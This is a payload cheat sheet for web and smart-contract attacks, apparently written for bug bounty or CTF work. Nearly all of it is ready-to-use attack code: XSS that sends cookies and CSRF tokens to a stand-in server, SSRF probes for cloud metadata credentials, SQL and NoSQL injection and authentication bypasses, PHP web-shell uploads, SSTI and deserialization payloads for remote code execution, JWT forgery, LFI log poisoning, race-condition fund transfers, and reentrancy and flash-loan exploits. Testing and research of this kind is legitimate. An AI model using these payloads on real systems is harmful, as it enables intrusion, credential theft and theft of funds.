# Payload Reference

## XSS Payloads

### Basic
```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
"><script>alert(1)</script>
```

### WAF Bypass
```
<details open ontoggle=alert(1)>
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>
<iframe srcdoc="<script>alert(1)</script>">
<math><mtext><table><mglyph><style><!--</style><img src onerror=alert(1)>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
```

### Context-Specific
```
# In attribute: " onmouseover="alert(1)" x="
# In JS string: ';alert(1)//
# In template: {{constructor.constructor('alert(1)')()}}
# In URL/href: javascript:alert(1)
# In SVG: <svg onload="alert(1)">
```

### Impact Proof (not alert)
```javascript
fetch('https://YOUR_SERVER/?c='+document.cookie)
new Image().src='https://YOUR_SERVER/?t='+document.querySelector('[name=csrf]').value
```

## SSRF Payloads

### Internal Targets
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/computeMetadata/v1/
http://169.254.169.254/metadata/v1/
```

### IP Bypass
```
http://127.0.0.1 → http://0x7f000001 → http://2130706433
http://017700000001 (octal)
http://[::ffff:169.254.169.254] (IPv6)
http://localtest.me (DNS → 127.0.0.1)
```

## SQLi Payloads

### Detection
```
' OR '1'='1
" OR "1"="1
' OR 1=1--
' UNION SELECT NULL--
' AND SLEEP(5)--
```

### Error-Based
```
' AND 1=CONVERT(int,(SELECT @@version))--
' AND extractvalue(1,concat(0x7e,(SELECT version())))--
```

## IDOR Payloads

### ID Manipulation
```
/api/users/YOUR_ID → /api/users/OTHER_ID
/api/users/100 → /api/users/101, /api/users/99, /api/users/0
UUID: try sequential, predictable, or null UUID
GraphQL: { node(id: "base64_encoded_id") { ... on User { email } } }
```

### Method Variation
```
GET /api/resource/123 → 403
PUT /api/resource/123 → 200 (method not checked)
DELETE /api/resource/123 → 200
PATCH /api/resource/123 → 200
```

### Version Downgrade
```
/api/v2/resource/123 → 403 (has auth)
/api/v1/resource/123 → 200 (old version missing auth)
```

## OAuth Payloads

### redirect_uri Bypass
```
redirect_uri=https://evil.com
redirect_uri=https://target.com.evil.com
redirect_uri=https://target.com@evil.com
redirect_uri=https://target.com%23@evil.com
redirect_uri=https://target.com/callback/../redirect?to=evil.com
redirect_uri=https://target.com/callback%2f..%2fredirect%3fto%3devil.com
```

## File Upload Payloads

### Extension Bypass
```
shell.php → shell.php.jpg → shell.pHp → shell.php%00.jpg
shell.php;.jpg → shell.php. → shell.php::$DATA
```

### Content-Type Bypass
```
Content-Type: image/png (with PHP content)
Magic bytes: GIF89a<?php system($_GET['c']); ?>
SVG XSS: <svg onload="alert(1)">
```

## Race Condition
```bash
# 20 parallel requests:
seq 1 20 | xargs -P 20 -I {} curl -s "https://target/api/apply-coupon" \
  -H "Authorization: Bearer TOKEN" -d '{"code":"DISCOUNT50"}'

# With timing via turbo-intruder or curl multi:
for i in $(seq 1 50); do
  curl -s "https://target/api/transfer" \
    -H "Authorization: Bearer TOKEN" \
    -d '{"amount":100,"to":"attacker"}' &
done; wait
```

## SSTI (Server-Side Template Injection)

### Jinja2 (Python/Flask)
```python
# Detection
{{7*7}}  # Returns 49
{{config}}  # Dumps Flask config

# RCE
{{''.__class__.__mro__[1].__subclasses__()[X]('whoami',shell=True,stdout=-1).communicate()[0].strip()}}

# Via config globals
{{config.__class__.__init__.__globals__['os'].popen('cat /flag').read()}}

# Filter bypass (dot blocked)
{%for c in [].__class__.__base__.__subclasses__()%}
{%if c.__name__=='catch_warnings'%}
{{c()._module.__builtins__['__import__']('os').popen('id').read()}}
{%endif%}
{%endfor%}

# Attribute access without dot
{{request['__class__']['__mro__'][1]}}
{{request|attr('__class__')}}
```

### Twig (PHP)
```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

### EJS (Node.js)
```
<%= process.mainModule.require('child_process').execSync('id') %>
```

### Velocity (Java)
```
#set($x='')##
#set($rt = $x.class.forName('java.lang.Runtime'))##
#set($chr = $x.class.forName('java.lang.Character'))##
#set($str = $x.class.forName('java.lang.String'))##
$rt.getRuntime().exec('id')
```

## Deserialization

### Python Pickle
```python
import pickle, base64, os
class RCE:
    def __reduce__(self):
        return (os.system, ('cat /flag',))
base64.b64encode(pickle.dumps(RCE()))
```

### PHP Unserialize
```php
O:8:"ClassName":1:{s:4:"prop";s:6:"system";}
# If __destruct or __wakeup calls user-controlled method
```

### Java
```bash
# Generate with ysoserial
java -jar ysoserial.jar CommonsCollections1 'id' | base64
```

### Node.js node-serialize
```javascript
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}
```

## JWT Attacks

### alg:none
```
# Header: {"alg":"none","typ":"JWT"}
# Base64: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
# Payload: eyJ1c2VyIjoiYWRtaW4ifQ
# Signature: (empty)
# Token: header.payload.
```

### RS256→HS256 Key Confusion
```bash
# Use the PUBLIC key as HMAC secret (sign with RS256 public key as HS256)
python3 -c "
import jwt
public_key = open('public.pem').read()
token = jwt.encode({'user':'admin'}, public_key, algorithm='HS256')
print(token)
"
```

### Weak Secret Brute Force
```bash
hashcat -a 0 -m 16500 jwt.txt wordlist.txt
# Or: jwt-cracker <token> -d 6  # brute force up to 6 chars
```

## LFI / Path Traversal

### PHP Wrappers
```
php://filter/convert.base64-encode/resource=index.php
php://input  (POST body as code)
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOyA/Pg==
expect://id
```

### Log Poisoning → RCE
```bash
# 1. Inject PHP in User-Agent header
curl -H "User-Agent: <?php system(\$_GET['c']); ?>" https://target/
# 2. Include the log file
curl "https://target/page?file=../../../../var/log/apache2/access.log&c=id"
```

### Bypass Filters
```
../ → ....// (recursive strip)
../ → ..%2f → %2e%2e%2f → %2e%2e/
../ → ..;/ (Tomcat/Spring)
```

## Prototype Pollution (Node.js)

### Detection
```json
{"__proto__": {"polluted": true}}
{"constructor": {"prototype": {"polluted": true}}}
```

### Escalation to RCE
```json
// If target uses child_process.fork/spawn with shell:true
{"__proto__": {"shell": "/proc/self/exe", "NODE_OPTIONS": "--require /proc/self/environ"}}
// Or via EJS template:
{"__proto__": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');//"}}
```

## NoSQL Injection (MongoDB)

### Auth Bypass
```json
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": "admin", "password": {"$gt": ""}}
```

### Data Extraction
```json
{"username": "admin", "password": {"$regex": "^a"}}
{"username": "admin", "password": {"$regex": "^ab"}}
// Iterate character by character
```

## DeFi / Smart Contract Attacks

### Reentrancy
```solidity
// Attack contract calls back into vulnerable withdraw before balance update
receive() external payable {
    if (address(target).balance >= amount) {
        target.withdraw(amount);
    }
}
```

### Flash Loan Pattern
```solidity
function attack() external {
    flashLoanProvider.borrow(1000000 ether, address(this));
}
function executeOperation(uint amount) external {
    target.swap(amount);    // Manipulate price
    target.arbitrage();     // Profit
    token.transfer(msg.sender, amount + fee);  // Repay
}
```

### Oracle Manipulation
```solidity
// If oracle uses spot price from AMM:
// 1. Flash borrow large amount
// 2. Swap to move price
// 3. Interact with protocol at manipulated price
// 4. Swap back and repay
```
